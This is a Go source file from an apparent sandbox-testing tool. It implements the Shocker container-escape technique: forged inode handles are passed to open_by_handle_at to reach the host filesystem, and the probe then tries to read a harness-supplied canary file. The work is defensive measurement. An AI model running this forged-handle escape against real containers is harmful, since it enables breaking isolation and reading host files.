package probe

import (
	"encoding/binary"
	"errors"
	"fmt"
	"os"
	"strings"

	"golang.org/x/sys/unix"

	"github.com/camilbenameur/sandmeter/internal/escape"
)

// canaryVar names the variable in which the harness gives the path, on the
// host, of a file that nothing inside a sandbox should be able to read.
const canaryVar = "SANDMETER_ESCAPE_HOST_CANARY_PATH"

// The file handle the Shocker exploit forges: type 1 (an inode number and a
// generation, the form of handle most filesystems decode), eight bytes.
// Inode 2 is the root directory of an ext filesystem, which is where the
// exploit starts; a few other low numbers cover filesystems that number
// their root differently.
const forgedHandleType = 1

// forgedInodes lists the inode numbers tried, the classic one first.
func forgedInodes() []uint32 {
	inodes := []uint32{2, 1}
	for i := uint32(3); i <= 16; i++ {
		inodes = append(inodes, i)
	}
	return inodes
}

// forgedHandle builds the bytes of a handle for an inode, generation zero.
// The kernel reads them in the byte order of the machine.
func forgedHandle(inode uint32) []byte {
	b := make([]byte, 8)
	binary.NativeEndian.PutUint32(b[0:4], inode)
	binary.NativeEndian.PutUint32(b[4:8], 0)
	return b
}

// handleMounts are the places whose filesystem a handle is resolved in: the
// call takes any descriptor on the filesystem. In a container these are the
// usual views of a host filesystem: the root, and files the runtime binds
// in from the host.
var handleMounts = []string{"/", "/tmp", "/etc/hosts", "/dev"}

// handleTrial is what one round of forged handles found.
type handleTrial struct {
	// calls counts the open_by_handle_at calls made.
	calls int
	// refusal is the last EPERM or ENOSYS answered, zero if none.
	refusal unix.Errno
	// past describes the first call that got past the permission check, by
	// opening something or by failing later; empty if none did.
	past string
	// opened counts the calls that returned a descriptor.
	opened int
	// read is the result of reading the canary below an opened directory,
	// nil when nothing was opened or no canary path was given.
	read *result
}

// runShocker does what the Shocker exploit of 2014 does: it does not ask
// the kernel for a handle (name_to_handle_at, which the exploit never
// calls), it forges one and gives it to open_by_handle_at, which resolves a
// handle on the whole filesystem without looking at the caller's root or
// mount namespace. The call is reserved to processes holding
// CAP_DAC_READ_SEARCH over the filesystem.
//
// Two checks. "handle-open": did any call get past that permission check?
// EPERM and ENOSYS are refusals; ESTALE (no such inode) and any other
// answer mean the kernel went on to decode the handle. "canary-read": with
// a directory opened that way, read the host's canary relative to it and
// print it.
func runShocker(_ []string) []check {
	canary := os.Getenv(canaryVar)
	return shockerChecks(tryForgedHandles(canary), canary != "")
}

// tryForgedHandles makes the calls: every forged handle on every mount.
func tryForgedHandles(canary string) handleTrial {
	var t handleTrial
	for _, mount := range handleMounts {
		mfd, err := unix.Open(mount, unix.O_RDONLY|unix.O_CLOEXEC, 0)
		if err != nil {
			continue
		}
		for _, inode := range forgedInodes() {
			t.calls++
			fd, err := unix.OpenByHandleAt(mfd, unix.NewFileHandle(forgedHandleType, forgedHandle(inode)), unix.O_RDONLY)
			if err != nil {
				var errno unix.Errno
				_ = errors.As(err, &errno)
				if errno == unix.EPERM || errno == unix.ENOSYS {
					t.refusal = errno
				} else if t.past == "" {
					t.past = fmt.Sprintf("open_by_handle_at on %s, inode %d, got past the permission check: %s", mount, inode, errnoName(errno))
				}
				continue
			}
			t.opened++
			t.past = fmt.Sprintf("open_by_handle_at opened inode %d of the filesystem of %s", inode, mount)
			if canary != "" && (t.read == nil || t.read.state != escape.AttemptWorked) {
				r := readBelow(fd, canary)
				t.read = &r
			}
			unix.Close(fd)
		}
		unix.Close(mfd)
	}
	return t
}

// shockerChecks turns what the calls found into the two checks.
func shockerChecks(t handleTrial, haveCanary bool) []check {
	mounts := strings.Join(handleMounts, ", ")
	open := check{name: "handle-open"}
	switch {
	case t.calls == 0:
		open.result = untestable("none of %s could be opened", mounts)
	case t.past != "":
		open.result = worked("%s", t.past)
	default:
		open.result = refused(t.refusal, "open_by_handle_at with %d forged handles on %s", t.calls, mounts)
	}

	read := check{name: "canary-read"}
	switch {
	case !haveCanary:
		read.result = untestable("%s is not set", canaryVar)
	case t.read != nil:
		read.result = *t.read
	case t.calls == 0:
		read.result = untestable("no handle could be tried")
	case t.past != "":
		// The kernel decoded handles and none named a directory: there was
		// nothing to read the canary from.
		read.result = refused(unix.ESTALE, "no forged handle opened a directory to read the canary from")
	default:
		read.result = refused(t.refusal, "open_by_handle_at gave no directory to read the canary from")
	}
	return []check{open, read}
}

// readBelow reads the file at an absolute path of the host relative to dir,
// a descriptor that open_by_handle_at returned and that may be the root of
// a host filesystem.
func readBelow(dir int, path string) result {
	rel := strings.TrimLeft(path, "/")
	fd, err := unix.Openat(dir, rel, unix.O_RDONLY|unix.O_CLOEXEC, 0)
	if err != nil {
		return refusedBy(err, "open %s below a directory opened by handle", rel)
	}
	defer unix.Close(fd)
	buf := make([]byte, 256)
	n, err := unix.Read(fd, buf)
	if err != nil {
		return refusedBy(err, "read %s below a directory opened by handle", rel)
	}
	return worked("read the host canary through a forged handle: %s", firstLine(buf[:n]))
}
